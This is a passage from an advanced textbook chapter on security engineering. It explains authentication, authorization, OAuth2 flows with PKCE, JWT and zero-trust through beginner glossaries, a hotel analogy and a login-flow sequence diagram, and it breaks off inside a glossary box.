# Chapter 33 — Security Engineering: Authentication, Authorization, and Zero-Trust at Scale

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Chapter** — One self-contained lesson of a curriculum (a curriculum is a planned sequence of lessons). This is Chapter 33. It builds on earlier chapters, but every term is explained again in these boxes so you can read it on its own.

**Computer / program / software** — A *computer* is a machine that follows very precise written instructions. A *program* (or *software*) is a set of such instructions, for example a web browser or the code behind a shopping website. A program that has been started and is working is said to be *running*.
- *Analogy:* the computer is a very fast, very literal clerk; the program is the instruction sheet.

**Server and client** — A *server* is a computer (or program) whose job is to wait for requests from other computers and answer them, for example the computers that deliver a website. A *client* is whoever sends the request, for example your phone's browser.
- *Analogy:* a restaurant. You (the client) place an order; the kitchen (the server) prepares and returns it.

**Network and Internet** — A *network* is a set of computers connected so they can send each other messages. The *Internet* is a giant network of networks. Messages can be read or altered by anyone who can get in the middle, which is why security matters.
- *Analogy:* a postal system. Anyone who handles your letter could in principle open it.

**Security / security engineering** — *Security* means protecting systems and the data in them from people who are not supposed to see or change them. *Security engineering* is the discipline of designing software so that protection is built into the structure, not added as an afterthought.
- *Analogy:* an architect who puts locks, walls and fire exits into the blueprint of a building, rather than a guard who is hired after the building is finished.

**Identity** — A reliable answer to "who is this?" for a person or program that is using a system, for example the user account `alice` or the program called `orders-service`.

**Authentication (often shortened to "authn")** — Proving that someone is who they claim to be. Typical proofs: a password, a fingerprint, a code sent to your phone.
- *Analogy:* showing your passport at an airport check-in desk.

**Authorization (often shortened to "authz")** — Deciding what an already-identified person or program is allowed to do. Knowing who you are is not the same as being allowed to do everything.
- *Analogy:* after check-in, your boarding pass lets you into the plane for your flight, but not into the cockpit.
- *Why it matters:* the chapter keeps these two ideas separate. Most real breaches come from mixing them up.

**Zero-trust** — A design philosophy: never trust a request just because of where it comes from (for example "it came from inside our own office network"). Every request must prove who it is and be checked every time.
- *Analogy:* a building where every single door checks your badge, even if you are already inside.

**At scale** — Describes a system that serves very large numbers of users, requests or machines (thousands or millions). Things that are easy for one user, like checking one password, become hard design problems when millions of checks per second are needed, and when thousands of separate programs must all agree on the rules.

**Difficulty: Advanced** — A rating meaning the ideas go into fine detail that even many working programmers do not fully know. Do not be discouraged: every term is explained from scratch in these boxes, and it is normal to read tricky parts twice.

**Importance: ★★★★★** — A rating out of five stars. Five stars is the highest: the chapter is considered essential for the career level the curriculum targets.

**Estimated Reading Time: 4.5 hours** — A guess at how long a careful reading takes, including the code. The unit "hours" is just clock time.

</details>

> **Difficulty:** Advanced | **Importance:** ★★★★★ | **Estimated Reading Time:** 4.5 hours

---

## Prerequisites

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Prerequisite** — A topic you should already know before starting something. Here it is a list of earlier chapters. If you are new, you do not need to have read them: the terms they cover are explained below in plain language.

**Client, server, request, response** — A *client* (such as your browser) sends a *request* ("please give me this page") to a *server* (a computer that waits for requests). The server sends back a *response*.
- *Analogy:* ordering at a restaurant; the order is the request, the plate you get is the response.

**HTTP (HyperText Transfer Protocol)** — The agreed "language" browsers and servers use to talk over the Internet. A *protocol* is simply an agreed set of rules for a conversation, like "say hello first, then ask your question".
- *Example:* your browser sends `GET /products` meaning "please give me the list of products".

**HTTP headers** — Small labelled notes that travel along with an HTTP request or response, before the main content. They carry information about the message rather than the message itself.
- *Analogy:* the writing on the outside of an envelope (sender, stamp, "fragile") as opposed to the letter inside.
- *Example:* a header `Authorization: Bearer <token>` says "here is my proof of identity".

**API (Application Programming Interface)** — A defined way for one program to ask another program to do something, for example "give me product 42". Websites and phone apps talk to servers through APIs.
- *Analogy:* a restaurant menu: it lists what you may ask for and in what form; you never walk into the kitchen.

**REST (Representational State Transfer)** — A popular style for designing web APIs in which each thing (a product, an order) has an address (a URL) and you use standard HTTP verbs on it: GET to read, POST to create, PUT to update, DELETE to remove. "REST semantics" means the agreed meaning of those verbs.

**Token** — A small piece of text that stands in for proof of identity or permission, so you do not have to show your password again and again.
- *Analogy:* a coat-check ticket or a festival wristband: once you have it you can come and go without repeating the paperwork.

**Encryption** — Scrambling data with a mathematical recipe so that only someone with the right *key* (a secret value) can unscramble it. Anyone who intercepts the scrambled data sees only noise.

**TLS (Transport Layer Security) and HTTPS** — *TLS* is the standard way to encrypt a connection between two computers and to confirm that you are talking to the real server. *HTTPS* is HTTP carried inside TLS, which is why a padlock appears in your browser. Its older name was SSL.
- *Analogy:* an armoured, tamper-evident tube through which the postal letters travel.

**Certificate / certificate infrastructure** — A *certificate* is a digital identity card for a server (or program): it states a name and contains that party's public key (a value others use to check its identity), and is signed by a trusted organisation called a *Certificate Authority* (CA). *Certificate infrastructure* (also called PKI, Public Key Infrastructure) means all the machinery that issues, distributes, renews and cancels certificates.
- *Analogy:* a passport issued by a government that other countries trust.

**Microservice** — A style of building a big application as many small programs, each doing one job (orders, payments, products), that talk to each other over the network. Each small program is a *service*.

**Proxy and sidecar proxy** — A *proxy* is a go-between program that receives traffic on behalf of another program. A *sidecar proxy* is a proxy placed right next to each service (like a motorcycle's sidecar) that handles the network chores such as encryption for it.

**Service mesh** — A layer of many sidecar proxies, managed together, that controls how all the microservices talk to one another (encryption, who may call whom, retries). Istio and Linkerd are well-known examples.

**mTLS (mutual TLS)** — Ordinary TLS only proves the *server's* identity to the client. In mutual TLS both sides show certificates, so each proves its identity to the other.
- *Analogy:* two spies who both must show valid ID before talking, not just one.

**API gateway** — A single front door program that sits in front of many services, receiving every outside request, and doing shared jobs such as checking identity, limiting request rates, and routing to the right service.

**JWT (JSON Web Token)** — A token in a standard text format that carries facts about a user and a cryptographic signature proving the facts were not altered. Explained fully later in "2. JWT: Structure, Validation, and Vulnerabilities".

**Edge** — The outer boundary of a system where requests first arrive from the Internet. "Validation at the edge" means checking the token at that front door before the request goes deeper.

</details>

- Chapter 4 (TLS, HTTPS, certificate infrastructure)
- Chapter 11 (API Design — HTTP headers, tokens, REST semantics)
- Chapter 15 (Service Mesh — mTLS, sidecar proxies)
- Chapter 31 (API Gateways — JWT validation at edge)

---

## Learning Objectives

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Learning objective** — A statement of what you should be able to do after finishing a chapter. This list is the chapter's promise to you. Every term in it is introduced here in brief; each gets a full treatment in its own section later.

**Identity provider (IdP) / auth server** — A dedicated service whose job is to check who people are (password, codes) and then hand out tokens saying "this person is verified". Many websites let you "log in with Google": Google is the IdP.
- *Analogy:* a passport office that many countries trust.

**OAuth2** — A standard set of rules that lets one application obtain limited access to something on your behalf without ever seeing your password. For example, a photo-printing site gets permission to read your photos from Google without you giving it your Google password. The "2" is the version number.
- *Analogy:* a valet key: it opens the car and starts the engine but not the glove box or boot.

**OIDC (OpenID Connect)** — A thin layer built on top of OAuth2 that adds "who is this person?" information (an ID token). OAuth2 alone is about *permission*; OIDC adds *login*.

**Flow (grant type)** — A named, step-by-step recipe for obtaining a token. OAuth2 has several recipes because different situations (a person at a laptop, a background program, a TV) need different steps. This chapter covers three: Authorization Code with PKCE, Client Credentials, and Device Flow.

**Authorization Code + PKCE** — The recipe for apps where a human logs in. The app is given a short-lived one-time *code*, which it trades for tokens. PKCE (pronounced "pixie", Proof Key for Code Exchange) adds a secret that stops a thief who steals the code from using it.

**Client Credentials** — The recipe for programs talking to programs, with no human involved: the program shows its own ID and secret and receives a token.

**Device Flow** — The recipe for gadgets that are awkward to type on (smart TVs, command-line tools): the device shows a short code and you approve it on your phone.

**Cryptographic guarantee** — A promise that is enforced by mathematics (for example "this data was not altered since it was signed"), not by trust or good manners.

**Signature (digital signature)** — A value computed from data using a secret key such that anyone holding the matching public key can verify the data is genuine and unchanged. Altering one letter breaks it.
- *Analogy:* a wax seal pressed with a ring that only you own; everyone can recognise the seal but nobody can fake it.

**Validation** — Checking that something is acceptable before you rely on it. "JWT validation" means checking a token's signature, expiry date and so on.

**Vulnerability** — A weakness in a system that an attacker can use to do something they should not be able to.

**Role-based access control (RBAC)** — A way to manage permissions by grouping them into *roles* (such as admin, editor, viewer) and giving each person one or more roles, instead of assigning permissions to each person one by one.
- *Analogy:* job titles in a company; a "cashier" badge opens the till, a "manager" badge also opens the safe.

**Permission** — One specific allowed action, like "read products" or "delete orders".

**O(n²) ("big-O of n squared")** — Notation describing how work grows with size n: if n doubles, the work becomes four times bigger. "Without O(n²) permission checks" means designing it so that adding more roles does not make each check explode in cost.
- *Example:* comparing every role against every other role among 1,000 roles needs about 1,000,000 comparisons; looking up one role directly needs 1.

**Open Policy Agent (OPA)** — An open-source program that makes yes/no authorization decisions according to written rules (a *policy*). Services ask OPA "is this allowed?" instead of each carrying its own rule code. *Decoupled* means kept separate so that the two can change independently, and *enforcement* means actually applying the decision (allowing or blocking the request).

**Policy** — A written rule set describing who may do what under which conditions.

**Perimeter security** — Protecting a network like a castle: strong outer wall (firewall), and everyone inside is trusted. It fails when an attacker gets inside, or when there is no clear "inside" (cloud, remote work).

**BeyondCorp** — Google's well-known implementation of zero-trust, where employees reach company applications from any network and each request is checked on identity and device health, rather than being trusted because they are on the office network.

**Secret** — A value that must stay hidden for security to hold: passwords, API keys, encryption keys, certificates' private keys.

**Secrets management / HashiCorp Vault** — *Secrets management* is the practice of storing, handing out and renewing secrets safely in one controlled place. *Vault* is a popular open-source product from the company HashiCorp that does this, including creating short-lived passwords on demand.

**Dynamic credentials and automatic rotation** — *Dynamic credentials* are temporary usernames and passwords created for one program at the moment it needs them and deleted automatically after a time. *Rotation* means regularly replacing a secret with a new one so that a stolen old one stops working.

**Okta** — A company whose product is an identity provider used by thousands of businesses for employee login. It suffered a well-known breach in 2023 that this chapter studies.

**Breach** — An incident in which an attacker gets unauthorised access to systems or data.

**Blast radius** — How much damage one failure or break-in can cause. A small blast radius means a problem stays contained.
- *Analogy:* watertight compartments in a ship: a leak floods one section, not the whole vessel.

**Supply chain (software supply chain) security** — Protecting everything that goes into producing software: the libraries you download, the build machines, the tools, the delivery process. An attacker who poisons one of these poisons everyone downstream.

**SLSA** (pronounced "salsa", Supply-chain Levels for Software Artifacts), **SBOM** (Software Bill of Materials), **Sigstore** — Three tools for supply-chain security: SLSA is a checklist of increasing maturity levels for build processes; an SBOM is an ingredients list of every component in a piece of software; Sigstore is a free service for digitally signing software and checking the signatures. Each has its own section later.

**SolarWinds** — A 2020 attack in which criminals broke into the build process of a widely used IT-management product and slipped malicious code into a genuine update that thousands of organisations then installed.

**Microservices** — Many small programs that cooperate over a network to make one application. *(explained fully in "Prerequisites" above)*

</details>

By the end of this chapter, you will be able to:

1. Explain the OAuth2 and OIDC flows (Authorization Code + PKCE, Client Credentials, Device Flow) and when each is appropriate
2. Describe the structure of a JWT, its cryptographic guarantees, and the five most critical validation vulnerabilities
3. Design a role-based access control (RBAC) system that scales to thousands of roles without O(n²) permission checks
4. Implement Open Policy Agent (OPA) for distributed, decoupled policy enforcement across microservices
5. Explain the zero-trust network model: why perimeter security fails, what replaces it, and how BeyondCorp implements it
6. Design a secrets management architecture using HashiCorp Vault with dynamic credentials and automatic rotation
7. Analyze the Okta 2023 breach and derive the architectural principles that would have contained the damage
8. Describe supply chain security (SLSA, SBOM, Sigstore) and how it prevents the SolarWinds class of attack

---

## Why This Matters

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Architectural property / emergent property** — A quality of the whole system's design (like security or speed) that comes from how all the parts fit together, not from any single part. "Emerges" means it appears as a result of many decisions combined, so it cannot be bolted on at the end.
- *Analogy:* a building's fire safety depends on the layout, doors, materials and alarms together, not on one fire extinguisher.

**Identity, authentication, authorization, access control** — *Identity* is who someone is; *authentication* is proving it; *authorization* is deciding what they may do; *access control* is the overall machinery that enforces those decisions. *(each explained fully in the chapter title block above and in later sections)*

**Trust / data flow** — *Trust* is how much you believe a piece of information or a caller without checking. *Data flow* is the path information takes through the system (from browser, to service, to database). Security design asks at each step: who may see this and how do I know?

**Payment service** — A program inside an online shop that handles charging customers' cards. It is a typical target because it handles money.

**SQL query performance** — SQL (Structured Query Language) is the language used to ask a database for data; a *query* is one such question. *Performance* is how fast it answers. The sentence says: a fast database is worthless if the front door is broken.

**Zero-latency caching** — *Latency* is the waiting time for a response. A *cache* is a small, fast memory where recently used answers are kept so the slow source need not be asked again. "Zero-latency" here is a playful exaggeration for "extremely fast".

**Endpoint** — One specific address on a server that does one job, for example `/orders/123`.

**JWT, token, signature** — A *token* is a small piece of text proving identity or permission; a *JWT* is a token in a standard format that is digitally signed. *(explained fully in "2. JWT: Structure, Validation, and Vulnerabilities")*

**Zero-day exploit** — An attack that uses a flaw nobody (not even the software's maker) knew about yet, so there has been "zero days" to prepare a fix. They are rare and expensive; the chapter's point is that most breaches use well-known mistakes instead.

**`alg:none` JWT attack** — A trick in which an attacker writes a token whose header says "algorithm: none" (meaning "this token has no signature"), and a careless server accepts it as valid. Explained fully in "JWT Attack Vulnerabilities".

**Signature algorithm** — The specific mathematical recipe used to create and check a signature (for example RS256 or HS256, covered later).

**Environment variable** — A named setting that the operating system hands to a running program, like `DATABASE_PASSWORD=abc`. Convenient, but other tools on the machine can often read them.

**Source code** — The human-readable text of a program, written by programmers. It is usually stored in a version-control system (Git) where every past version is kept forever, so a secret placed in source code is nearly impossible to fully remove.

**Secrets manager** — A product built to store and distribute secrets safely, with logs of who read what. Examples: HashiCorp Vault, AWS Secrets Manager.

**IAM (Identity and Access Management) permissions** — The rules in a cloud provider (like Amazon Web Services) that say which identity may perform which actions on which cloud resources. "Overly broad IAM permissions" means giving much more access than the job needs.

**Perimeter security / network location as identity** — Believing "if the request comes from our internal network, it must be legitimate". Attackers who get inside inherit that trust. *(explained fully in "5. Zero-Trust Network Architecture (BeyondCorp Model)")*

**Credential / rotation / compromise** — A *credential* is anything used to prove identity (password, key, token). *Compromise* means an attacker may have obtained it. *Rotation* means replacing it with a new one, which makes the stolen copy useless.

**Okta 2023** — A real security incident at an identity-provider company (details in "Okta 2023 Breach").

**Mechanistic model** — Understanding the actual inner workings (the "mechanism": step by step what happens) rather than memorising rules. It lets you reason about situations the rules never covered.

**Distributed system** — A system made of many computers that cooperate over a network to behave like one service. Security is harder here because every connection between parts is a place where an attacker can listen or pretend to be someone else.

**Checklist** — A fixed list of things to tick off. The chapter says it wants understanding, not just ticking.

</details>

Security is not a feature you add at the end. It is an architectural property that emerges from every decision you make about identity, trust, data flow, and access control. A payment service with perfect SQL query performance and zero-latency caching is worthless if an attacker can call any endpoint as any user because JWT validation was implemented incorrectly.

The breaches that dominate headlines are rarely "zero-day exploits" or exotic attacks. They are almost always the result of predictable architectural failures:

- Trusting a token without validating its signature algorithm (the `alg:none` JWT attack)
- Storing secrets in environment variables or source code instead of a secrets manager
- Granting overly broad IAM permissions because "we'll tighten it later" (they never do)
- Trusting network location as a proxy for identity (the perimeter security failure)
- Not rotating credentials after a suspected compromise (Okta 2023)

These failures are not inevitable. They are the result of not understanding the security model clearly enough to implement it correctly. This chapter provides that understanding — not as a checklist, but as a mechanistic model of how identity, authorization, and trust work in distributed systems, so you can reason about novel situations rather than just memorizing rules.

---

## Mental Model

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Mental model** — A simplified picture in your head of how something works, good enough to predict its behaviour. This section gives you a short one for security.

**Request** — One message from a client or another program asking a server to do something. Every click that loads data causes at least one request.

**Authentication ("who is making this request?")** — Verifying identity, for example via a password or a signed token. *(explained fully in the chapter title block above)*

**Authorization ("are they allowed?")** — Checking the policy for the specific action requested. *(explained fully in the chapter title block above)*

**Transport security ("should I trust the channel?")** — Protecting the path the message travels along: encryption so nobody can read it, and integrity so nobody can change it, plus assurance that you are talking to the real party. TLS is the standard tool. The *channel* is the connection between the two ends.
- *Analogy:* sending a valuable letter in a locked, sealed armoured van instead of an open postcard.

**In transit** — While data is travelling across a network, as opposed to "at rest", meaning sitting on a disk. "Encrypt in transit" means scramble it while it moves.

**Implicit trust** — Trusting without anyone ever deciding to or checking. Zero-trust removes implicit trust.

**Network location** — Where a request seems to come from, such as an internal address on the company network versus an address on the open Internet. Zero-trust says location alone must never decide trust.

**Peer service** — Another program of equal standing in the same application (for example the inventory service calling the products service).

**Internal network** — A private network (such as inside a company or a cloud account) that outsiders cannot reach directly, as opposed to the public Internet.

**Zero-trust** — Never trust by location; always verify identity, always enforce authorization, always encrypt in transit. *(explained fully in the chapter title block above)*

</details>

***Security in a distributed system is the discipline of answering three questions for every request: Who is making this request (authentication)? Are they allowed to do what they're asking (authorization)? Should I trust the channel this request arrived on (transport security)? Zero-trust extends the third question: Never trust any channel implicitly based on network location. Always verify identity, always enforce authorization, always encrypt in transit — regardless of whether the request comes from the internet or from a peer service on the same internal network.***

---

## Intuition: The Hotel Key Card Analogy

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Analogy** — Explaining a new idea by comparing it to a familiar one. The whole section maps security ideas to a hotel.

**Authentication = checking in** — Proving identity (here, with a passport) so the system knows who you are. *(explained fully in the chapter title block above)*

**Token** — A small object or piece of text that proves something about you so you need not prove it again. Here: the hotel key card. In software it is usually a text string. *(also introduced in "Prerequisites")*

**Cryptographically signed** — Marked with a digital signature created by a secret key, so that anyone can check it is genuine and unmodified but nobody without the key can forge it. A hotel key card with a hidden, unforgeable code is the picture.

**Artifact** — Any concrete thing produced or used in software work: a token, a file, a built program package. Here "a signed artifact" means a signed token.

**Authorization = what the key card opens** — The set of doors your card works on. Software equivalent: the list of actions you may perform, called *access rights* or *permissions*. *(explained fully in the chapter title block above)*

**Access rights / encode** — *Access rights* are what you may do. To *encode* is to write information into some format; "the card encodes these rights" means the rights are stored on the card (or in the token).

**Loyalty member / premium / staff only** — The analogy's way of saying that different people get different permissions depending on their category. In software these categories are *roles*.

**Zero-trust (every door checks)** — Even if you are already inside, each door checks your card. In software: even a request from inside the company network is checked every time. *(explained fully in the chapter title block above)*

**Secrets rotation (re-keying the locks)** — Regularly changing passwords, keys and similar secrets so that an old stolen copy stops working, just as old key cards stop working after the hotel re-keys its locks.

**JWT** — A signed token; the "hotel key card". *(explained fully in "2. JWT: Structure, Validation, and Vulnerabilities")*

**OAuth2** — The standard check-in process for obtaining such a card. *(explained fully in "Learning Objectives" above)*

**RBAC / ABAC** — Two ways to decide which doors a card opens. *RBAC* (Role-Based Access Control) is by job title; *ABAC* (Attribute-Based Access Control) is by detailed properties such as "your department, the time of day, who owns this item". Both are explained in their own sections.

**Vault / Secrets Manager** — A secure product that stores secrets and re-keys them on schedule, the "key management system". *(explained fully in "Learning Objectives" above and "6. Secrets Management with HashiCorp Vault")*

</details>

Think of authentication and authorization as a hotel system:

- **Authentication** = checking in at the front desk. The receptionist verifies your identity (passport), confirms your reservation, and gives you a key card. The key card is a **token** — a cryptographically signed artifact that proves your identity.
- **Authorization** = what your key card can access. Room 412 (your room), gym (open to all guests), pool (premium rooms only), executive lounge (loyalty members), kitchen (staff only). The key card encodes these access rights.
- **Zero-trust** = the hotel doesn't trust that anyone inside the building is legitimately there. Even if you're already inside, every door checks your key card — including the elevator, the gym, and the kitchen. Being physically present inside the hotel doesn't grant you blanket access.
- **Secrets rotation** = periodically, the hotel rekeyes all the locks. Old key cards stop working. Guests get new cards. A stolen key card from last month no longer opens anything.

The JWT is the hotel key card. OAuth2 is the check-in process. RBAC/ABAC is the door lock system. Zero-trust is the policy of checking every door every time. Vault/Secrets Manager is the key management system that rekeyes on schedule.

---

## Visual Explanation: OAuth2 Authorization Code Flow

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Diagram / sequence diagram** — A picture of a conversation over time. Each vertical line is a participant (browser, app, auth server, API); each horizontal arrow is a message from one to another; time flows downward. Read it like a comic strip, top to bottom.

**Participants in the diagram** — *User* is you. *Browser* is the program you use to view websites. *Your App (Client)* is the application that wants access (in OAuth2 vocabulary a "client" is the app that wants a token). *Auth Server (IdP)* is the service that checks your identity and issues tokens. *Your API* is the service holding the data the app wants.

**Client (OAuth2 sense) / public client** — Careful: here "client" means the *application* requesting access. A *public client* is one that cannot keep a secret hidden (a mobile app or a JavaScript app can be taken apart by anyone who downloads it), so it cannot safely contain a password of its own.

**Redirect** — The server answering "go over to this other address instead". The browser follows it automatically, which is how you get bounced to the Google login page and back.

**URL, query string and parameters** — A URL is a web address. After a `?` come *parameters*: `name=value` pairs joined by `&`. In `GET /authorize?client_id=abc&response_type=code`, the parameters are `client_id` (which app is asking) and `response_type` (what kind of answer is wanted: `code`).

**GET / POST** — Two HTTP verbs: `GET` asks to read something; `POST` sends data to be processed. `GET /authorize?...` reads a page; `POST /token` submits information to exchange a code for tokens.

**`/authorize` and `/token` endpoints** — Two standard addresses on the auth server: `/authorize` is where the user's browser is sent to log in and approve; `/token` is where the app, directly, trades a code for tokens.

**`client_id`** — A public name that identifies the app to the auth server (like a business registration number). Not a secret.

**`redirect_uri`** — The address the auth server must send the user back to after login. It must be registered in advance, so attackers cannot redirect the code elsewhere. (URI is a close cousin of URL.)

**Authorization code (`code`, `AUTH_CODE`)** — A short-lived, single-use ticket the auth server gives the browser after login. The app trades it for real tokens. It is useless on its own, which is the point: it can pass through the (less trustworthy) browser safely.
- *Analogy:* a claim slip you hand over at a counter to collect the real parcel.

**`state` / CSRF token** — A random value the app creates and checks when the user comes back, to make sure the response belongs to a login the app itself started. *CSRF (Cross-Site Request Forgery)* is an attack where a malicious website tricks your browser into sending a request you did not intend. The `state` value defeats a variant of it.

**PKCE (Proof Key for Code Exchange)** — Extra protection for the code. The app invents a random secret (`code_verifier`), sends only a scrambled fingerprint of it (`code_challenge`) at the start, and reveals the original at the end. Only the app that started the login can reveal the matching original.
- *Analogy:* you give the counter a sealed envelope's fingerprint at the start; at pickup you must open an identical envelope to prove you are the same person.

**`code_verifier` / `code_challenge`** — The random secret and its fingerprint, respectively.

**SHA256 (SHA-256)** — A hash function: a mathematical recipe that turns any input into a fixed-length 256-bit "fingerprint". The same input always gives the same fingerprint, a tiny change gives a totally different one, and you cannot work backwards from fingerprint to input.
- *Example:* the fingerprint of "hello" looks like a long random hex string; "hello!" gives a completely different one.

**`==` (equality check)** — "Is the left side equal to the right side?" In the diagram: `SHA256(verifier) == code_challenge` means the auth server hashes the verifier it received and checks it matches the challenge it was given at the start.

**Access token** — A token the API accepts as proof the caller may do certain things. Usually short-lived.

**Refresh token** — A longer-lived token used only to get a new access token when the old one expires, without making the user log in again.

**ID token (OIDC)** — A token about *who the user is* (name, email), as opposed to an access token that is about *what they can do*.

**JWT** — The signed token format used for the access token here. *(explained fully in "2. JWT: Structure, Validation, and Vulnerabilities")*

**Validate JWT (offline)** — Checking the token's signature and contents using only a locally stored public key, without phoning the auth server each time. "Offline" here means "without a network call", so it is fast.

**Interception (code interception attack)** — An attacker secretly obtaining the authorization code while it travels (for example a malicious app on the same phone registered to the same redirect address). Without PKCE they could trade it for tokens; with PKCE they lack the verifier.

**Entropy / "256 bits of entropy"** — How unpredictable a random value is. A bit is a 0 or 1; 256 bits of entropy means 2²⁵⁶ possibilities, a number so large that guessing is impossible in practice.

**Arrow types in the diagram** — `───>` and `<───` are just messages going right and left; `│` are the participants' timelines.

</details>

```
Authorization Code + PKCE Flow (Web/Mobile Applications)
─────────────────────────────────────────────────────────

User Browser         Your App (Client)        Auth Server (IdP)     Your API
     │                      │                       │                   │
     │  1. Login button      │                       │                   │
     │─────────────────────>│                       │                   │
     │                      │ 2. Generate:          │                   │
     │                      │   code_verifier       │                   │
     │                      │   code_challenge=     │                   │
     │                      │   SHA256(verifier)    │                   │
     │                      │                       │                   │
     │  3. Redirect to IdP  │                       │                   │
     │<─────────────────────│                       │                   │
     │  GET /authorize?     │                       │                   │
     │    client_id=abc     │                       │                   │
     │    redirect_uri=...  │                       │                   │
     │    code_challenge=.. │                       │                   │
     │    response_type=code│                       │                   │
     │──────────────────────────────────────────────>│                   │
     │                      │                       │                   │
     │  4. Login form       │                       │                   │
     │<──────────────────────────────────────────────│                   │
     │  5. Submit username/password                  │                   │
     │──────────────────────────────────────────────>│                   │
     │                      │                       │                   │
     │  6. Redirect with code│                       │                   │
     │<──────────────────────────────────────────────│                   │
     │  ?code=AUTH_CODE     │                       │                   │
     │  &state=CSRF_TOKEN   │                       │                   │
     │──────────────────────>│                       │                   │
     │                      │ 7. POST /token        │                   │
     │                      │   code=AUTH_CODE      │                   │
     │                      │   code_verifier=...   │                   │
     │                      │   client_id=abc       │                   │
     │                      │──────────────────────>│                   │
     │                      │                       │ Verify:           │
     │                      │                       │ SHA256(verifier)  │
     │                      │                       │ == code_challenge │
     │                      │ 8. Returns tokens     │                   │
     │                      │<──────────────────────│                   │
     │                      │   access_token (JWT)  │                   │
     │                      │   refresh_token       │                   │
     │                      │   id_token (OIDC)     │                   │
     │                      │                       │                   │
     │                      │ 9. API call with JWT  │                   │
     │                      │──────────────────────────────────────────>│
     │                      │                       │ 10. Validate JWT  │
     │                      │                       │     (offline)     │
     │                      │ 11. API response      │                   │
     │                      │<──────────────────────────────────────────│

PKCE (Proof Key for Code Exchange) prevents authorization code interception:
  Without PKCE: attacker intercepts auth code → exchanges for tokens
  With PKCE: code_verifier never leaves the app; attacker has code but not verifier
  → Cannot exchange intercepted code for tokens
```

---

## Core Concepts

### 1. OAuth2 Flows: Choosing the Right One

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**OAuth2** — A standard set of rules that lets an application get limited access to your data held by another service, without ever handling your password. *(explained fully in "Learning Objectives" above)*

**Grant type (flow)** — A named step-by-step recipe for getting a token. "Grant" means "the permission being handed over"; "flow" means the sequence of messages. Different situations need different recipes, in the same way that you apply for a passport differently from a library card.

**Client (OAuth2 sense)** — The application that wants a token. This is not the human user. A web app, a phone app and a background job can each be a client.

**Client context** — The circumstances the client runs in: is a human present? Can the program keep a secret safe? Does it have a keyboard? The right recipe depends on the answers.

**Authorization Code, Client Credentials, Device Authorization** — Three of the recipes, covered in the next subsections. Two older recipes you may read about are *Implicit* (hands the token directly to the browser; now discouraged because tokens can leak) and *Resource Owner Password Credentials* (the app collects the user's password itself, which defeats the purpose of OAuth2; also discouraged).

**Choosing the right one** — The skill the section teaches: matching a situation to the safest recipe. Quick guide: human at a browser or phone, use Authorization Code + PKCE; two programs and no human, use Client Credentials; gadget with no keyboard, use Device Flow.

*Note:* the chapter says "four grant types" and then discusses Device Flow and Token Refresh as well. In the official standards the original four are Authorization Code, Implicit, Password and Client Credentials, while Device Authorization (RFC 8628) and Refresh Token are additional grants. This does not affect the lessons.

</details>

OAuth2 defines four grant types (flows), each appropriate for different client contexts:

#### Authorization Code + PKCE (Web and Mobile Apps)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Use case** — A typical situation where a technique is used. Here: "a human logs into an app".

**Web app / mobile app / SPA** — A *web app* runs mostly on a server and shows pages in a browser. A *mobile app* is installed on a phone. A *SPA (Single-Page Application)* is a web app whose program code is downloaded into your browser and runs there, updating the page without reloading. Code that runs on the user's own device can be inspected by that user.

**Identity Provider (IdP)** — The service that checks who you are and issues tokens (Google, Okta, your company's login system). *(explained fully in "Learning Objectives" above)*

**Credentials / password** — *Credentials* are the proof of identity a user types (username and password). A key property here: with this recipe the app never sees the password; the user types it only into the IdP's own page.

**Public client** — An app that cannot keep a secret (mobile apps and SPAs), because anyone can unpack the app and read whatever is inside. *(explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**Client secret** — A password that belongs to the app itself (not a user) and proves the app's identity to the IdP. Safe only in programs running on a server you control. Public clients cannot have one, which is exactly why PKCE exists.

**Access token / refresh token** — The short-lived pass used for API calls, and the longer-lived one used only to get new passes. `1h` means one hour, `30 days` is thirty days. Short life limits damage if one is stolen. *(explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**PKCE (Proof Key for Code Exchange)** — Protection that makes a stolen authorization code useless to the thief. *(explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**Random / `random_base64_url(32)`** — A made-up name (pseudo-code, not a real function) meaning "produce 32 random bytes and write them as text using URL-safe Base64". A *byte* is a unit of data holding 256 possible values; 32 bytes = 256 bits. It must come from a *cryptographically secure* random generator, one whose output an attacker cannot predict.

**Base64 / Base64URL (BASE64URL)** — A way of writing any binary data using only 64 safe text characters (letters, digits and two symbols) so it can travel inside URLs and text files. The URL-safe version swaps `+` and `/` for `-` and `_` and drops the `=` padding. **It is encoding, not encryption**: anyone can decode it.
- *Example:* the text `hi` becomes `aGk`.

**Entropy** — A measure of unpredictability. "256 bits of entropy" means there are 2²⁵⁶ equally likely values (a 78-digit number of possibilities), so guessing is hopeless.

**SHA256** — A *hash function* that turns any data into a fixed 256-bit fingerprint that cannot be reversed. `BASE64URL(SHA256(code_verifier))` reads inside-out: fingerprint the verifier, then write the fingerprint as URL-safe text. *(explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**`code_verifier` and `code_challenge`** — The app's secret random string and its fingerprint. The challenge is sent first, the verifier last.

